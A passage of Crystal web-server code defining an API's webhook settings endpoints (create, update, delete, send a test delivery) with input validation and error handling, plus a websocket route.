      name = body["name"]?.try &.as_s?
      if name.nil?
        next error(env, 400, "name is required")
      end
      if (err = validate_webhook_name(name))
        next error(env, 400, err)
      end
      name = name.strip

      url = body["url"]?.try &.as_s?
      if url.nil?
        next error(env, 400, "url is required")
      end
      url = url.strip
      if (err = validate_webhook_url(url))
        next error(env, 400, err)
      end

      events = body["events"]?.try &.as_s?
      if (err = validate_webhook_events(events))
        next error(env, 400, err)
      end

      template = body["template"]?.try &.as_s?
      if (err = validate_webhook_template(template))
        next error(env, 400, err)
      end

      # Absent / null / non-boolean all fall back to the default (true);
      # same leniency as the other endpoints' optional booleans.
      enabled = body["enabled"]?.try &.as_bool?
      enabled = true if enabled.nil?

      webhook =
        begin
          store.create_webhook(name, url, events: events, template: template,
            enabled: enabled)
        rescue ex : SQLite3::Exception
          # Lost a name-uniqueness race against a concurrent create.
          next error(env, 409, "webhook name already exists")
        end
      json(env, 201) do |b|
        b.object do
          b.field "webhook" { webhook.to_json(b) }
        end
      end
    end

    patch "/api/v1/settings/webhooks/:id" do |env|
      id = env.params.url["id"].to_i64?
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body

      old = id ? store.webhook(id) : nil
      next error(env, 404, "webhook not found") unless old

      name = body["name"]?.try &.as_s?
      if name
        name = name.strip
        if (err = validate_webhook_name(name))
          next error(env, 400, err)
        end
      end

      url = body["url"]?.try &.as_s?
      if url
        url = url.strip
        if (err = validate_webhook_url(url))
          next error(env, 400, err)
        end
      end

      events = body["events"]?.try &.as_s?
      if (err = validate_webhook_events(events))
        next error(env, 400, err)
      end

      template = body["template"]?.try &.as_s?
      if (err = validate_webhook_template(template))
        next error(env, 400, err)
      end

      enabled = body["enabled"]?.try &.as_bool?

      updated =
        begin
          store.update_webhook(old.id, name: name, url: url, events: events,
            template: template, enabled: enabled)
        rescue ex : SQLite3::Exception
          next error(env, 409, "webhook name already exists")
        end
      next error(env, 404, "webhook not found") unless updated

      json(env) do |b|
        b.object do
          b.field "webhook" { updated.to_json(b) }
        end
      end
    end

    delete "/api/v1/settings/webhooks/:id" do |env|
      id = env.params.url["id"].to_i64?
      deleted = id ? store.delete_webhook(id) : nil
      next error(env, 404, "webhook not found") unless deleted
      json(env) { |b| b.object { b.field "ok", true } }
    end

    # Delivers one sample payload synchronously (ignores the enabled flag
    # and the events filter — an explicit operator request) and reports the
    # endpoint's answer: {"ok": bool, "status": int|null, "error": str|null}
    # (status null / ok false = the endpoint could not be reached).
    post "/api/v1/settings/webhooks/:id/test" do |env|
      id = env.params.url["id"].to_i64?
      webhook = id ? store.webhook(id) : nil
      next error(env, 404, "webhook not found") unless webhook

      # Drain an (optional) request body first: an unread body makes the
      # server close the connection, killing keep-alive.
      parse_json_body(env)

      result = webhooks.deliver_sample(webhook)
      status = result[:status]
      ok = !status.nil? && (200..299).includes?(status.not_nil!)
      json(env) do |b|
        b.object do
          b.field "ok", ok
          b.field "status", status
          b.field "error", result[:error]
        end
      end
    end
  end

  # -------------------------------------------------------------- websocket

  private def self.register_ws_routes
    # Auth is enforced by AuthHandler (Bearer header or ?token= query).
    ws "/api/v1/ws" do |socket, _env|
      hub.add(socket)
      socket.on_close do
        hub.remove(socket)
      end
      socket.on_message do |_message|
        # Client-to-server messages are unused in v1.
      end
    end
  end
end
